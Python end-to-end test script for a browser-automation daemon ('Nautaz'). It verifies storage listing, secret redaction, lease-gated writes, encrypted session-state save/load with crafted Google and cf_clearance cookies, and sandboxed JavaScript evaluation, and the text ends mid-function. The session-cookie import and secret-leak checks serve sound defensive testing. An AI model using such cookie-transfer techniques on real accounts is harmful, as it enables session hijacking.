#!/usr/bin/env python3
"""Spec 027: `storage`, `state save/load` and restricted `evaluate` with real CEF and a local
fixture only (`*.localhost` resolves to loopback in Chromium).

- R1 storage list/get/set/remove/clear per origin and area; a `set` is seen by the page;
  sessionStorage/localStorage isolated per space.
- R2 sensitive keys/values redacted without length; a sensitive `set` value becomes a
  tracked secret (scrubbed from every later output).
- R3 `indexedDb` lists databases, stores and counts, never values.
- R4 writes need the lease, reads do not.
- R5 `state save`: explicit absolute path, 0600, no overwrite unless `overwrite`, never in
  Nautaz folders, never through a symlink.
- R6 domains required; spec 017 policy (cf_clearance never loaded, sensitive sites out unless
  `allowSensitive`, SOURCE_SIGNOUT_RISK with synthetic .google.com cookies).
- R7 `state load` only into a fresh space; the session works in the fixture; it is a
  `status.cookieSessions` entry (`source:"stateFile"`) that `cookies clear` removes.
- R8 no state content (cookie or storage values) in responses, evidence, activity or logs.
- R9 evaluate: EVALUATE_DISABLED without the process switch (and policy cannot be opened),
  POLICY_DENY without the space policy, policy.evaluate refused over MCP.
- R10 isolated world: no page globals either way, shared DOM.
- R11 limits: busy loop and pending promise -> EVALUATE_TIMEOUT (page still answers), too
  large -> EVALUATE_RESULT_TOO_LARGE, oversized code -> INVALID_ARGUMENT, throw ->
  EVALUATE_EXCEPTION.
- R12 result redacted; evidence keeps the code, size and hash, never the result.
- R13 evaluate in a plan only with allowEvaluate (never over MCP).

Spec 033 (follow-up, same script):
- R2 `state save {encrypt:true}`: `nautaz.state/v2` envelope (AES-256-GCM, key in the
  Secret Service), nothing readable in the file, load opens it; a changed byte or header ->
  STATE_FILE_INVALID; an unknown key id or no Secret Service -> STATE_KEY_UNAVAILABLE.
- R3 `state` by `name` in the `state` folder (CLI and MCP act); over MCP never a path,
  `..` or a symlink; policy.state/evaluate still refused over MCP.
- R4 `world:"main"`: needs --allow-evaluate-main-world + policy evaluate:main; calls the
  app's functions; evidence records the world.
- R5 recipe: `route` continue for the own origin + abort `*` keeps evaluate from reaching a
  third party (the third-party fixture receives nothing).

Daemons: A without `--allow-evaluate`, B with it, C with both evaluate switches, D with a
dead session bus (no Secret Service). Keys: by default C uses the debug-only test keyring
(`NAUTAZ_TEST_STATE_KEYRING`); `NAUTAZ_E2E_REAL_KEYRING=1` makes C use the user's real
Secret Service (creates the "Nautaz state file key" item once). Headless without any
window when DISPLAY is unset; never pass --xephyr.

Usage:
  export LD_LIBRARY_PATH=$PWD/target/debug
  env -u DISPLAY -u WAYLAND_DISPLAY python3 examples/e2e_s3_storage027.py $PWD/target/debug/nautaz
"""
import json
import os
import pathlib
import stat
import time

from gate_common import Daemon, Fixture, Mcp, run_gate, wait_until

SESSION_SECRET = "SID-SECRET-7f3a91c2"
JWT = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyLTQyIn0.c2lnbmF0dXJlLXZhbHVlLTEyMzQ"
SET_SECRET = "SET-SECRET-VALUE-5b8e"
ORDER_VALUE = "ORDER-VALUE-SECRET-91"
PAGE_GLOBAL = "PAGE-GLOBAL-SECRET-3c"
CF_VALUE = "CF-CLEARANCE-SECRET-77"
GOOGLE_VALUE = "GOOGLE-SID-SECRET-55"
SECRETS = [SESSION_SECRET, JWT, SET_SECRET, ORDER_VALUE, PAGE_GLOBAL, CF_VALUE, GOOGLE_VALUE]

LOGIN = """<!doctype html><meta charset="utf-8"><title>wait</title><script>
localStorage.setItem('theme', 'dark');
localStorage.setItem('cart', '[1,2]');
localStorage.setItem('auth_token', '%s');
sessionStorage.setItem('step', '1');
window.appSecret = '%s';
window.app = {version: () => '1.2.3-app'};
setInterval(() => {
  document.body && (document.body.dataset.nz = typeof window.__nzEval);
  if (document.body && document.body.dataset.fromEval) document.title = 'seen:' + document.body.dataset.fromEval;
}, 50);
const open = indexedDB.open('app', 3);
open.onupgradeneeded = () => {
  const db = open.result;
  const store = db.createObjectStore('orders', {keyPath: 'id'});
  store.createIndex('by_total', 'total');
  db.createObjectStore('drafts', {autoIncrement: true});
};
open.onsuccess = () => {
  const tx = open.result.transaction('orders', 'readwrite');
  for (const id of [1, 2, 3]) tx.objectStore('orders').put({id, total: id * 10, note: '%s'});
  tx.oncomplete = () => { document.title = 'ready'; };
};
</script><body><h1>Tienda</h1><h2>Cuenta</h2></body>""" % (JWT, PAGE_GLOBAL, ORDER_VALUE)

ECHO = """<!doctype html><meta charset="utf-8"><title>wait</title><script>
document.title = 'echo:' + JSON.stringify({theme: localStorage.getItem('theme'),
  step: sessionStorage.getItem('step'), keys: Object.keys(localStorage).sort()});
</script>"""


def account(handler, _query):
    logged = SESSION_SECRET in handler.headers.get("Cookie", "")
    body = """<!doctype html><meta charset="utf-8"><title>wait</title><script>
document.title = 'acct:' + JSON.stringify({logged: %s, theme: localStorage.getItem('theme')});
</script>""" % ("true" if logged else "false")
    return 200, {"Content-Type": "text/html; charset=utf-8"}, body


def login(_handler, _query):
    return 200, {
        "Content-Type": "text/html; charset=utf-8",
        "Set-Cookie": f"sid={SESSION_SECRET}; Path=/; HttpOnly; Max-Age=3600",
    }, LOGIN


def title_of(d, space, prefix, timeout=8):
    status = wait_until(
        lambda: (lambda s: s if s.get("title", "").startswith(prefix) else None)(d.status(space)),
        timeout,
    )
    return status["title"] if status else d.status(space).get("title")


def json_title(d, space, prefix):
    title = title_of(d, space, prefix)
    try:
        return json.loads(title[len(prefix):])
    except Exception:  # noqa: BLE001
        return {"raw": title}


def goto(d, space, url, lease=None, timeout=15):
    params = {"space": space, "url": url}
    if lease:
        params["lease"] = lease
    d.call("navigate", params)
    status = wait_until(
        lambda: (lambda s: s if s["phase"] in ("loaded", "failed") and s.get("url", "").startswith(url) else None)(
            d.status(space)
        ),
        timeout,
    )
    assert status and status["phase"] == "loaded", ("load failed", url, status)
    time.sleep(0.25)
    return status


def mcp_tool(mcp, name, arguments):
    """(is_error, payload): mapping errors are JSON-RPC errors, daemon errors `isError`."""
    reply = mcp.rpc("tools/call", {"name": name, "arguments": arguments})
    if "error" in reply:
        return True, reply["error"]
    result = reply["result"]
    payload = json.loads(result["content"][0]["text"])
    return bool(result.get("isError")), payload


def leaks(text):
    return [secret for secret in SECRETS if secret in text]


def body(session, r):
    fixture = Fixture({"/login": login, "/echo": ECHO, "/account": account})
    port = fixture.base.rsplit(":", 1)[1]
    origin = f"http://tienda.localhost:{port}"
    headless = ("--headless",) if not os.environ.get("DISPLAY") else ()
    a = Daemon(session, name="a", extra_args=headless)
    b = Daemon(session, name="b", extra_args=headless + ("--allow-evaluate",))
    outputs = []  # every response, for the leak search (R2/R8/R12)

    def call(d, method, params=None, ok=True):
        reply = d.raw(method, params)
        outputs.append(json.dumps(reply))
        if ok is None:
            return reply
        assert reply.get("ok") is ok, (method, params, reply)
        return reply["result"] if ok else reply["error"]

    try:
        r.check("both daemons ready", a.ready() and b.ready())
        auth = session.root / "home" / "auth"
        auth.mkdir(mode=0o700)

        # ---------- capabilities ----------
        caps_a, caps_b = call(a, "capabilities"), call(b, "capabilities")
        r.check("capabilities.commands lists storage, state, evaluate",
                all(c in caps_a.get("commands", []) for c in ("storage", "state", "evaluate")), caps_a.get("commands"))
        r.check("capabilities.evaluate.enabled false without --allow-evaluate, true with it",
                caps_a.get("evaluate", {}).get("enabled") is False and caps_b.get("evaluate", {}).get("enabled") is True,
                [caps_a.get("evaluate"), caps_b.get("evaluate")])
        r.check("capabilities.state/storage present",
                caps_a.get("state", {}).get("format") == "nautaz.state/v1" and "indexedDb" in caps_a.get("storage", {}).get("actions", []))

        # ---------- R1-R4 storage (daemon B) ----------
        s1 = b.create_space()
        lease = call(b, "space.claim", {"space": s1, "owner": "e2e-027"})["lease"]
        call(b, "evidence", {"space": s1, "action": "start", "lease": lease})
        goto(b, s1, f"{origin}/login", lease)
        r.check("fixture login ready (cookie + localStorage + IndexedDB)", title_of(b, s1, "ready") == "ready")

        listing = call(b, "storage", {"space": s1, "action": "list"})
        items = {item["key"]: item for item in listing.get("items", [])}
        r.check("R1 list defaults to the main document origin and the local area",
                listing.get("origin") == origin and listing.get("area") == "local", listing)
        r.check("R1 list has keys and sizes, never values",
                items.get("theme", {}).get("bytes") == 4 and "value" not in json.dumps(listing).replace('"values"', ""), listing)
        r.check("R2 sensitive key auth_token flagged without length",
                items.get("auth_token") == {"key": "auth_token", "sensitive": True}, items.get("auth_token"))
        got = call(b, "storage", {"space": s1, "action": "get", "keys": ["theme", "auth_token", "nope"]})
        values = {item["key"]: item for item in got.get("items", [])}
        r.check("R1 get returns a plain value", values.get("theme", {}).get("value") == "dark", got)
        r.check("R2 get redacts a sensitive value without length",
                values.get("auth_token") == {"key": "auth_token", "value": "[redacted]", "sensitive": True}, values.get("auth_token"))
        r.check("R1 get marks a missing key", values.get("nope", {}).get("missing") is True, values.get("nope"))
        session_list = call(b, "storage", {"space": s1, "action": "list", "area": "session"})
        r.check("R1 sessionStorage of the space", [i["key"] for i in session_list.get("items", [])] == ["step"], session_list)

        # R4: a lease is active -> writes need it, reads do not.
        e = call(b, "storage", {"space": s1, "action": "set", "items": {"theme": "light"}}, ok=False)
        r.check("R4 set without the lease -> LEASE_REQUIRED", e.get("code") == "LEASE_REQUIRED", e)
        r.check("R4 reads work without the lease", call(b, "storage", {"space": s1, "action": "get", "keys": ["theme"]})["items"][0]["value"] == "dark")
        setr = call(b, "storage", {"space": s1, "action": "set", "lease": lease,
                                   "items": {"theme": "light", "api_token": SET_SECRET, "tmp": "x"}})
        r.check("R1 set reports keys, no values", setr.get("set") == 3 and SET_SECRET not in json.dumps(setr), setr)
        removed = call(b, "storage", {"space": s1, "action": "remove", "lease": lease, "keys": ["tmp", "absent"]})
        r.check("R1 remove counts the keys that existed", removed.get("removed") == 1, removed)
        goto(b, s1, f"{origin}/echo", lease)
        echo = json_title(b, s1, "echo:")
        r.check("R1 the page sees the set value", echo.get("theme") == "light" and "tmp" not in echo.get("keys", []), echo)
        r.check("R2 the sensitive set value is scrubbed from the page title",
                SET_SECRET not in json.dumps(b.status(s1)), b.status(s1).get("title"))
        cleared = call(b, "storage", {"space": s1, "action": "clear", "area": "session", "lease": lease})
        r.check("R1 clear session area", cleared.get("cleared") == 1, cleared)
        r.check("R1 session area empty after clear",
                call(b, "storage", {"space": s1, "action": "list", "area": "session"}).get("total") == 0)
        e = call(b, "storage", {"space": s1, "action": "list", "origin": "https://never-loaded.example"}, ok=False)
        r.check("R1 origin without a document in the space -> STORAGE_ORIGIN_NOT_LOADED",
                e.get("code") == "STORAGE_ORIGIN_NOT_LOADED", e)

        s2 = b.create_space()
        b.goto(s2, f"{origin}/echo")
        echo2 = json_title(b, s2, "echo:")
        r.check("R1 another space has its own localStorage and sessionStorage",
                echo2.get("theme") is None and echo2.get("step") is None and echo2.get("keys") == [], echo2)

        idb = call(b, "storage", {"space": s1, "action": "indexedDb"})
        dbs = {db["name"]: db for db in idb.get("databases", [])}
        stores = {s["name"]: s for s in dbs.get("app", {}).get("stores", [])}
        r.check("R3 indexedDb lists database, version and stores",
                dbs.get("app", {}).get("version") == 3 and set(stores) == {"orders", "drafts"}, idb)
        r.check("R3 indexedDb counts entries, never values",
                stores.get("orders", {}).get("count") == 3 and stores.get("orders", {}).get("indexes") == 1
                and ORDER_VALUE not in json.dumps(idb), stores)

        # ---------- R9-R13 evaluate ----------
        # Daemon A: no process switch.
        sa = a.create_space()
        a.goto(sa, f"{origin}/echo")
        e = call(a, "evaluate", {"space": sa, "expression": "1+1"}, ok=False)
        r.check("R9 without --allow-evaluate -> EVALUATE_DISABLED", e.get("code") == "EVALUATE_DISABLED", e)
        e = call(a, "policy", {"space": sa, "evaluate": "allow"}, ok=False)
        r.check("R9 policy.evaluate allow refused without the process switch", e.get("code") == "EVALUATE_DISABLED", e)
        r.check("R9 policy evaluate deny is always accepted",
                call(a, "policy", {"space": sa, "evaluate": "deny"})["policies"]["evaluate"] == "deny")

        # Daemon B: switch on, policy deny by default.
        goto(b, s1, f"{origin}/login", lease)
        title_of(b, s1, "ready")
        e = call(b, "evaluate", {"space": s1, "lease": lease, "expression": "1+1"}, ok=False)
        r.check("R9 switch on but space policy deny (default) -> POLICY_DENY", e.get("code") == "POLICY_DENY", e)
        r.check("R9 status.policies.evaluate deny by default", b.status(s1).get("policies", {}).get("evaluate") == "deny")
        mcp = Mcp(b)
        try:
            is_error, reply = mcp_tool(mcp, "act", {"action": "policy", "space": s1, "lease": lease, "policy": {"evaluate": "allow"}})
            r.check("R9 policy.evaluate refused over MCP", is_error and "MCP" in json.dumps(reply), reply)
            r.check("R9 MCP did not change the policy", b.status(s1).get("policies", {}).get("evaluate") == "deny")
            is_error, reply = mcp_tool(mcp, "act", {"action": "evaluate", "space": s1, "lease": lease, "evaluate": {"expression": "1"}})
            r.check("R9 MCP act evaluate without the space policy -> POLICY_DENY", is_error and "POLICY_DENY" in json.dumps(reply), reply)
            is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": s1, "lease": lease,
                                               "state": {"action": "save", "path": str(auth / "m.json"), "allDomains": True}})
            r.check("D5/033 R3 no state path over MCP (name only)", is_error and "name" in json.dumps(reply)
                    and not (auth / "m.json").exists(), reply)
            is_error, reply = mcp_tool(mcp, "inspect", {"action": "storage", "space": s1, "storage": {"action": "get", "keys": ["auth_token", "theme"]}})
            r.check("D5 MCP inspect storage get (redacted)", not is_error and "[redacted]" in json.dumps(reply)
                    and JWT not in json.dumps(reply), reply)
            is_error, reply = mcp_tool(mcp, "act", {"action": "storage", "space": s1, "lease": lease, "storage": {"action": "set", "items": {"mcp": "1"}}})
            r.check("D5 MCP act storage set", not is_error and reply.get("set") == 1, reply)
            # Only the user (CLI) opens the space.
            code, opened = b.cli("policy", {"space": s1, "lease": lease, "evaluate": "allow"})
            r.check("R9 the user allows the space with nautaz cli policy",
                    code == 0 and opened.get("result", {}).get("policies", {}).get("evaluate") == "allow", opened)
            is_error, reply = mcp_tool(mcp, "act", {"action": "evaluate", "space": s1, "lease": lease,
                                               "evaluate": {"function": "(s) => document.querySelectorAll(s).length", "arg": "h1, h2"}})
            r.check("D5 MCP act evaluate once both keys are on", not is_error and reply.get("result") == 2, reply)
            is_error, reply = mcp_tool(mcp, "run", {"space": s1, "lease": lease, "steps": [{"op": "evaluate", "expression": "1"}]})
            r.check("R13 MCP plans never carry evaluate", is_error, reply)
        finally:
            mcp.close()

        e = call(b, "evaluate", {"space": s1, "expression": "1"}, ok=False)
        r.check("R9 evaluate is lease-gated", e.get("code") == "LEASE_REQUIRED", e)
        ev = lambda **params: call(b, "evaluate", {"space": s1, "lease": lease, **params}, ok=None)  # noqa: E731
        res = ev(function="(sel) => [...document.querySelectorAll(sel)].map(e => e.tagName)", arg="h1, h2")
        r.check("R10 function + arg runs and returns JSON", res.get("ok") and res["result"]["result"] == ["H1", "H2"]
                and res["result"].get("world") == "isolated" and res["result"].get("bytes") == 11, res)
        res = ev(expression="typeof window.appSecret")
        r.check("R10 the script does not see page globals", res.get("ok") and res["result"]["result"] == "undefined", res)
        res = ev(expression="window.__nzEval = 'x'; document.body.dataset.fromEval = 'yes'; true")
        r.check("R10 evaluate writes the shared DOM", res.get("ok"), res)
        seen = title_of(b, s1, "seen:")
        r.check("R10 the page sees the DOM change", seen == "seen:yes", seen)
        res = ev(expression="document.body.dataset.nz")
        r.check("R10 the page does not see the script's globals", res.get("ok") and res["result"]["result"] == "undefined", res)
        res = ev(expression="new Promise(r => setTimeout(() => r(document.title), 50))")
        r.check("R11 promises are awaited", res.get("ok") and res["result"]["result"] == "seen:yes", res)

        started = time.monotonic()
        res = ev(expression="while (true) {}", timeoutMs=500)
        elapsed = time.monotonic() - started
        r.check("R11 busy loop -> EVALUATE_TIMEOUT with effectsMayHaveApplied",
                not res.get("ok") and res["error"]["code"] == "EVALUATE_TIMEOUT"
                and res["error"].get("effectsMayHaveApplied") is True, res)
        r.check("R11 the busy loop stopped near timeoutMs", elapsed < 3.0, f"{elapsed:.2f}s")
        res = ev(expression="1 + 1")
        r.check("R11 the page still answers after the timeout", res.get("ok") and res["result"]["result"] == 2, res)
        r.check("R11 the page renderer is alive", b.status(s1).get("phase") == "loaded")
        started = time.monotonic()
        res = ev(expression="new Promise(() => {})", timeoutMs=500)
        r.check("R11 a pending promise -> EVALUATE_TIMEOUT",
                not res.get("ok") and res["error"]["code"] == "EVALUATE_TIMEOUT" and time.monotonic() - started < 4, res)
        res = ev(expression="'x'.repeat(5000)", maxResultBytes=1024)
        r.check("R11 too large -> EVALUATE_RESULT_TOO_LARGE with sizes",
                not res.get("ok") and res["error"]["code"] == "EVALUATE_RESULT_TOO_LARGE"
                and res["error"].get("maxResultBytes") == 1024 and res["error"].get("bytes") == 5002, res)
        res = ev(expression="1;" + " " * 17000)
        r.check("R11 code over 16 KiB -> INVALID_ARGUMENT", not res.get("ok") and res["error"]["code"] == "INVALID_ARGUMENT", res)
        res = ev(expression="throw new Error('bad thing ' + 42)")
        r.check("R11 throw -> EVALUATE_EXCEPTION with the message, no stack",
                not res.get("ok") and res["error"]["code"] == "EVALUATE_EXCEPTION"
                and "bad thing 42" in res["error"]["message"] and "\n" not in res["error"]["message"], res)
        res = ev(expression="({token: localStorage.getItem('auth_token'), jwt: localStorage.getItem('auth_token') + '',"
                            " api: localStorage.getItem('api_token'), password: 'hunter2', theme: localStorage.getItem('theme')})")
        result = res.get("result", {}).get("result", {})
        r.check("R12 the result is redacted (sensitive keys, JWT, tracked secrets)",
                res.get("ok") and result.get("token") == "[redacted]" and result.get("jwt") == "[redacted]"
                and result.get("password") == "[redacted]" and result.get("theme") == "dark"
                and not leaks(json.dumps(res)), res)
        res = ev(expression="[localStorage.getItem('api_token')]")
        r.check("R12 a tracked secret is scrubbed from any string", res.get("ok") and SET_SECRET not in json.dumps(res), res)
        res = ev(expression="1", frame="f9")
        r.check("evaluate on an unknown frame fails", not res.get("ok"), res)

        # R13 plan.
        steps = [{"op": "evaluate", "function": "(s) => document.querySelectorAll(s).length", "arg": "h1", "as": "n"},
                 {"op": "evaluate", "expression": "document.title"}]
        e = call(b, "plan", {"space": s1, "lease": lease, "steps": steps}, ok=False)
        r.check("R13 plan with evaluate without allowEvaluate -> INVALID_ARGUMENT",
                e.get("code") == "INVALID_ARGUMENT" and "allowEvaluate" in e.get("message", ""), e)
        plan = call(b, "plan", {"space": s1, "lease": lease, "allowEvaluate": True, "steps": steps})
        r.check("R13 plan with allowEvaluate runs the steps",
                plan.get("ok", True) and plan["steps"][0]["result"]["result"] == 1 and plan["steps"][1]["ok"], plan)

        # ---------- R5-R8 state ----------
        state_path = auth / "tienda.json"
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(state_path)}, ok=False)
        r.check("R6 save without domains -> INVALID_ARGUMENT", e.get("code") == "INVALID_ARGUMENT", e)
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": "auth/x.json", "allDomains": True}, ok=False)
        r.check("R5 relative path -> STATE_PATH_INVALID", e.get("code") == "STATE_PATH_INVALID", e)
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save",
                              "path": str(session.root / "artifacts" / "x.json"), "allDomains": True}, ok=False)
        r.check("R5 path inside the artifacts folder -> STATE_PATH_INVALID", e.get("code") == "STATE_PATH_INVALID", e)
        e = call(b, "state", {"space": s1, "action": "save", "path": str(state_path), "domains": ["tienda.localhost"]}, ok=False)
        r.check("R5 state is lease-gated", e.get("code") == "LEASE_REQUIRED", e)
        saved = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(state_path), "domains": ["tienda.localhost"]})
        mode = stat.S_IMODE(state_path.stat().st_mode) if state_path.exists() else None
        r.check("R5 save writes the file 0600", mode == 0o600, oct(mode or 0))
        r.check("R5 save reports counts and sha256, no values",
                saved.get("cookies") == 1 and saved.get("origins") == 1 and saved.get("localStorageItems") >= 4
                and len(saved.get("sha256", "")) == 64 and not leaks(json.dumps(saved)), saved)
        content = json.loads(state_path.read_text())
        r.check("R5 the file is nautaz.state/v1 with the session cookie and localStorage",
                content.get("format") == "nautaz.state/v1"
                and any(c["name"] == "sid" and c["value"] == SESSION_SECRET and c["httpOnly"] for c in content["cookies"])
                and any(i["name"] == "auth_token" for i in content["origins"][0]["localStorage"]), list(content))
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(state_path), "domains": ["tienda.localhost"]}, ok=False)
        r.check("R5 existing file -> STATE_EXISTS", e.get("code") == "STATE_EXISTS", e)
        again = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(state_path),
                                  "domains": ["tienda.localhost"], "overwrite": True})
        r.check("R5 overwrite:true replaces it (still 0600)", again.get("cookies") == 1
                and stat.S_IMODE(state_path.stat().st_mode) == 0o600, again)
        link = auth / "link.json"
        link.symlink_to(state_path)
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(link),
                              "domains": ["tienda.localhost"], "overwrite": True}, ok=False)
        r.check("R5 a symlink is refused", e.get("code") == "STATE_PATH_INVALID", e)
        other = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(auth / "other.json"), "domains": ["other.localhost"]})
        r.check("R6 the domain filter leaves the rest out", other.get("cookies") == 0 and other.get("origins") == 0, other)
        call(b, "policy", {"space": s1, "lease": lease, "state": "deny"})
        e = call(b, "state", {"space": s1, "lease": lease, "action": "save", "path": str(auth / "deny.json"), "allDomains": True}, ok=False)
        r.check("policy state:deny -> POLICY_DENY", e.get("code") == "POLICY_DENY", e)
        call(b, "policy", {"space": s1, "lease": lease, "state": "allow"})

        # R7 load into a fresh space.
        e = call(b, "state", {"space": s2, "action": "load", "path": str(state_path), "domains": ["tienda.localhost"]}, ok=False)
        r.check("R7 load into a navigated space -> STATE_SPACE_NOT_FRESH", e.get("code") == "STATE_SPACE_NOT_FRESH", e)
        s3 = b.create_space()
        before = len(fixture.requests)
        loaded = call(b, "state", {"space": s3, "action": "load", "path": str(state_path), "domains": ["tienda.localhost"]})
        r.check("R7 load reports counts and a cookie session, no values",
                loaded.get("cookies") == 1 and loaded.get("localStorageItems") >= 4 and loaded.get("cookieSession")
                and not leaks(json.dumps(loaded)), loaded)
        sessions = b.status(s3).get("cookieSessions", [])
        r.check("R7 status.cookieSessions has the stateFile session",
                len(sessions) == 1 and sessions[0].get("source") == "stateFile" and sessions[0].get("profile") == "tienda.json"
                and sessions[0].get("id") == loaded.get("cookieSession"), sessions)
        r.check("R7 seeding sent nothing to the fixture", len(fixture.requests) == before,
                fixture.requests[before:])
        b.goto(s3, f"{origin}/account")
        acct = json_title(b, s3, "acct:")
        r.check("R7 the loaded session is active (cookie sent, localStorage present)",
                acct.get("logged") is True and acct.get("theme") == "dark", acct)
        call(b, "cookies", {"action": "clear", "space": s3, "session": loaded.get("cookieSession")})
        b.goto(s3, f"{origin}/account?again=1")
        acct = json_title(b, s3, "acct:")
        r.check("R7 cookies clear session removes it", acct.get("logged") is False and not b.status(s3).get("cookieSessions"), acct)

        # R6 policy on load: synthetic file with cf_clearance and .google.com cookies.
        future = time.time() + 3600
        crafted = {
            "format": "nautaz.state/v1", "createdAt": "2026-12-06T10:00:00Z", "nautazVersion": "test",
            "cookies": [
                {"name": "sid", "value": SESSION_SECRET, "domain": "tienda.localhost", "path": "/", "expires": future,
                 "httpOnly": True, "secure": False, "sameSite": "lax"},
                {"name": "cf_clearance", "value": CF_VALUE, "domain": ".tienda.localhost", "path": "/", "expires": future,
                 "httpOnly": True, "secure": False, "sameSite": "none"},
                {"name": "SID", "value": GOOGLE_VALUE, "domain": ".google.com", "path": "/", "expires": future,
                 "httpOnly": True, "secure": True, "sameSite": "none"},
            ],
            "origins": [{"origin": "https://accounts.google.com", "localStorage": [{"name": "k", "value": GOOGLE_VALUE}]}],
        }
        crafted_path = auth / "crafted.json"
        crafted_path.write_text(json.dumps(crafted))
        crafted_path.chmod(0o600)
        s4 = b.create_space()
        loaded = call(b, "state", {"space": s4, "action": "load", "path": str(crafted_path),
                                   "domains": ["tienda.localhost", "google.com"]})
        codes = [w.get("code") for w in loaded.get("warnings", [])]
        r.check("R6 cf_clearance never loaded (deviceBound) and google left out (sensitive)",
                loaded.get("cookies") == 1 and loaded["skipped"]["cookies"].get("deviceBound") == 1
                and "DEVICE_BOUND_SKIPPED" in codes and "SENSITIVE_SKIPPED" in codes
                and loaded.get("origins") == 0, loaded)
        jar = call(b, "cookies", {"action": "list", "space": s4})
        names = {c.get("name") for c in jar.get("cookies", [])}
        r.check("R6 the jar has sid only", names == {"sid"}, names)
        s5 = b.create_space()
        loaded = call(b, "state", {"space": s5, "action": "load", "path": str(crafted_path),
                                   "domains": ["google.com"], "allowSensitive": ["google"]})
        codes = [w.get("code") for w in loaded.get("warnings", [])]
        r.check("R6 allowSensitive google loads it with SOURCE_SIGNOUT_RISK",
                loaded.get("cookies") == 1 and "SOURCE_SIGNOUT_RISK" in codes, loaded)
        e = call(b, "state", {"space": b.create_space(), "action": "load", "path": str(auth / "missing.json"), "allDomains": True}, ok=False)
        r.check("R5 load of a missing file -> STATE_PATH_INVALID", e.get("code") == "STATE_PATH_INVALID", e)
        bad = auth / "bad.json"
        bad.write_text(json.dumps({"format": "nautaz.state/v9", "cookies": [{"value": CF_VALUE}]}))
        e = call(b, "state", {"space": b.create_space(), "action": "load", "path": str(bad), "allDomains": True}, ok=False)
        r.check("STATE_FORMAT on another version, without echoing values",
                e.get("code") == "STATE_FORMAT" and CF_VALUE not in json.dumps(e), e)

        # ---------- R8/R12 evidence, activity, logs ----------
        exported = call(b, "evidence", {"space": s1, "action": "export", "lease": lease})
        timeline_path = pathlib.Path(exported.get("timeline") or exported.get("path", ""))
        if timeline_path.is_dir():
            timeline_path = timeline_path / "timeline.json"
        timeline = json.loads(timeline_path.read_text()) if timeline_path.is_file() else {}
        raw = json.dumps(timeline)
        by_op = {}
        for entry in timeline.get("entries", []):
            by_op.setdefault(entry.get("op"), []).append(entry)
        first_ok = next((e for e in by_op.get("evaluate", []) if (e.get("data") or {}).get("resultSha256")), None)
        r.check("R12 evidence keeps evaluate code, size and hash, never the result",
                first_ok is not None and "document.querySelectorAll" in json.dumps(first_ok.get("args"))
                and first_ok["args"].get("arg") == "[redacted]" and first_ok.get("effects") is True
                and "result" not in (first_ok.get("data") or {}), first_ok)
        state_entries = [e for e in by_op.get("state", []) if (e.get("data") or {}).get("sha256")]
        r.check("R8 evidence keeps state path, counts and sha256",
                state_entries and state_entries[0]["data"].get("cookies") == 1, state_entries[:1])
        storage_sets = [e for e in by_op.get("storage", []) if (e.get("args") or {}).get("action") == "set" and e.get("ok")]
        r.check("R2 evidence keeps storage keys and sizes only",
                storage_sets and storage_sets[0]["args"]["items"].get("theme") == {"bytes": 5}
                and storage_sets[0]["args"]["items"].get("api_token") == {"sensitive": True}, storage_sets[:1])
        reexecution = timeline.get("reexecution", {})
        skipped_ops = {s.get("op") for s in reexecution.get("skipped", [])}
        r.check("R8 state never in the re-execution plan; evaluate marked requiresEvaluate",
                "state" in skipped_ops and not any(s.get("op") == "state" for s in reexecution.get("plan", {}).get("steps", []))
                and any(a.get("requiresEvaluate") for a in reexecution.get("annotations", [])), reexecution.get("skipped"))
        r.check("R8/R12 no secret in the evidence timeline", not leaks(raw), leaks(raw))
        activity = call(b, "activity", {"space": s1})
        r.check("R8 activity lists the commands without secrets",
                any(e.get("method") in ("state", "evaluate", "storage") or e.get("command") in ("state", "evaluate", "storage")
                    for e in activity.get("entries", [])) and not leaks(json.dumps(activity)), str(activity)[:300])
        status_all = json.dumps([b.status(s) for s in (s1, s2, s3, s4, s5)])
        r.check("R8 no secret in status of any space", not leaks(status_all), leaks(status_all))
        console = json.dumps(call(b, "console", {"space": s1}))
        r.check("R8 no secret in the console buffer", not leaks(console), leaks(console))
        spec033(session, r, fixture, origin, call, outputs, auth)
        all_out = "\n".join(outputs)
        r.check("R2/R8/R12 no secret in any response", not leaks(all_out), leaks(all_out))
    finally:
        for d in (a, b):
            d.shutdown()
        fixture.close()
    logs = "".join(p.read_text(errors="replace") for p in session.root.glob("serve-*.std*"))
    r.check("R8 no secret in the daemon logs", not leaks(logs), leaks(logs))


def spec033(session, r, fixture, origin, call, outputs, auth):
    headless = ("--headless",) if not os.environ.get("DISPLAY") else ()
    real_keyring = os.environ.get("NAUTAZ_E2E_REAL_KEYRING") == "1"
    keyring_env = {} if real_keyring else {"NAUTAZ_TEST_STATE_KEYRING": str(session.root / "test-keyring")}
    c = Daemon(session, name="c", extra_args=headless + ("--allow-evaluate", "--allow-evaluate-main-world"),
               extra_env=keyring_env)
    # D: no Secret Service at all (dead session bus) and no test keyring.
    d = Daemon(session, name="d", extra_args=headless + ("--allow-evaluate",),
               extra_env={"DBUS_SESSION_BUS_ADDRESS": f"unix:path={session.root}/no-bus"})
    third = Fixture({"/collect": "<!doctype html><title>collected</title>"})
    third_origin = third.base.replace("127.0.0.1", "tracker.localhost")
    try:
        r.check("033 daemons C and D ready", c.ready() and d.ready())
        caps = call(c, "capabilities")
        r.check("033 capabilities: state name/encryption, evaluate worlds and main world on",
                caps["state"].get("encryption", {}).get("format") == "nautaz.state/v2"
                and caps["evaluate"].get("worlds") == ["isolated", "main"]
                and caps["evaluate"].get("mainWorld", {}).get("enabled") is True, [caps.get("state"), caps.get("evaluate")])
        dirs = call(c, "artifacts", {"action": "dirs"})
        state_dir = pathlib.Path(dirs["dirs"]["state"]["path"])
        r.check("033 R3 artifacts dirs lists the state folder (default <artifacts>/state)",
                state_dir == session.root / "artifacts" / "state" and dirs["dirs"]["state"]["flag"] == "--state-dir", dirs["dirs"].get("state"))

        sc = c.create_space()
        lease = call(c, "space.claim", {"space": sc, "owner": "e2e-033"})["lease"]
        call(c, "evidence", {"space": sc, "action": "start", "lease": lease})
